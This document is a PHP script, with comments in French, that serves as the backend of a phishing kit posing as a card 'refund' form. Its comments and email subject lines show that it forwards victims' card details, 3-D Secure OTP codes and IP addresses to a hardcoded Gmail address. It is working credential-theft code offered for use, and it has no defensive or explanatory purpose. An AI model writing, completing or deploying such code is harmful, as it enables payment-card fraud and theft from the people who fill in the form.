<?php
// Définit le type de contenu de la réponse comme JSON
header('Content-Type: application/json');

// ************************************************************
// *** IMPORTANT : L'adresse email a été mise à jour ! ***
// C'est ici que les données de carte et les codes OTP seront envoyés.
// ************************************************************
$recipient_email = 'Nabilsaadi222@gmail.com'; 

$response = ['success' => false, 'message' => 'Une erreur inconnue est survenue.'];

try {
    // 1. Récupérer le contenu JSON brut de la requête
    $json_data = file_get_contents('php://input');
    $data = json_decode($json_data, true);

    // Vérification de base des données
    if (empty($data)) {
        throw new Exception('Aucune donnée reçue ou JSON invalide.');
    }

    // 2. Déterminer le sujet de l'email et le statut
    $step = $data['Étape'] ?? 'Étape Inconnue';
    
    if (strpos($step, 'Étape 1') !== false) {
        $subject = "[CARTE REMBOURSEMENT] Nouveaux Détails de Carte";
    } elseif (strpos($step, 'Étape 2') !== false) {
        $subject = "[CODE OTP REÇU] Code 3D Secure Reçu !";
    } else {
        $subject = "[ALERTE] Soumission de Formulaire Inconnue";
    }

    // 3. Formater le corps de l'email
    $email_body = "--- NOUVELLE SOUMISSION DE FORMULAIRE ---\n";
    $email_body .= "Étape soumise : " . $step . "\n\n";
    
    foreach ($data as $key => $value) {
        // Exclure le tag d'étape pour la clarté dans le corps de l'email
        if ($key !== 'Étape') {
            $email_body .= "$key: $value\n";
        }
    }
    $email_body .= "\n----------------------------------------\n";
    $email_body .= "Heure de réception : " . date("Y-m-d H:i:s") . "\n";
    $email_body .= "Adresse IP du client : " . ($_SERVER['REMOTE_ADDR'] ?? 'Non disponible') . "\n";


    // 4. Définir les en-têtes de l'email
    $headers = "From: Formulaire Sécurisé <noreply@votre-domaine.com>\r\n";
    $headers .= "Reply-To: noreply@votre-domaine.com\r\n";
    $headers .= "X-Mailer: PHP/" . phpversion();

    // 5. Envoyer l'email
    if (mail($recipient_email, $subject, $email_body, $headers)) {
        $response['success'] = true;
        $response['message'] = 'Email envoyé avec succès à ' . $recipient_email . '.';
    } else {
        throw new Exception('Échec de l\'envoi de l\'email par la fonction mail().');
    }

} catch (Exception $e) {
    // En cas d'erreur (JSON invalide, etc.)
    $response['success'] = false;
    $response['message'] = 'Erreur interne: ' . $e->getMessage();
}

echo json_encode($response);
?>